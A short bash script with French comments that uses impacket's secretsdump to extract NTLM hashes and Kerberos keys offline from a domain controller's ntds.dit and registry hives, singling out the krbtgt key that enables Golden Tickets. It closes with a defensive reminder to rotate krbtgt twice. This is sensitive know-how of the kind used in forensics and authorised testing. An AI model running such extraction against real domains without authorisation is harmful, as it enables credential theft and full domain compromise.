#!/bin/bash
# secretsdump_ad_offline.sh
#
# Contexte : sauvegarde d'un ntds.dit + ruches SYSTEM/SAM/SECURITY
# d'un contrôleur de domaine Active Directory. Objectif : extraire les secrets
# (hash NTLM, clés Kerberos AES) 100% hors-ligne, sans accès réseau au DC.
#
# secretsdump.py (impacket) utilise la Boot Key de SYSTEM pour déchiffrer la
# PEK (Password Encryption Key) stockée dans ntds.dit, puis déchiffre tous
# les attributs sensibles de chaque objet AD (dont krbtgt, la clé la plus
# critique : elle signe tous les tickets Kerberos du domaine).
#
# Usage:
#   ./secretsdump_ad_offline.sh /chemin/vers/dossier_avec_les_5_fichiers

set -euo pipefail

SRC_DIR="${1:?Usage: $0 <dossier contenant ntds.dit, SYSTEM, SAM, SECURITY>}"

pip3 install impacket --break-system-packages -q 2>&1 | tail -3 || true

echo "[*] Fichiers en entrée :"
ls -lah "${SRC_DIR}"/{ntds.dit,SYSTEM,SAM,SECURITY} 2>/dev/null

echo "[*] Extraction complète (secrets AD offline)..."
cd "${SRC_DIR}"
secretsdump.py \
    -ntds ntds.dit \
    -system SYSTEM \
    -sam SAM \
    -security SECURITY \
    LOCAL | tee secretsdump_output.txt

echo ""
echo "[*] Extrait spécifique krbtgt (clé la plus critique — permet un Golden Ticket) :"
grep -i "krbtgt" secretsdump_output.txt || echo "krbtgt non trouvé dans la sortie."

echo ""
echo "[i] Rappel défensif : après toute compromission suspectée du hash/clé"
echo "    krbtgt, il faut le régénérer DEUX FOIS (les tickets déjà émis"
echo "    restent valides jusqu'à expiration/rotation complète)."
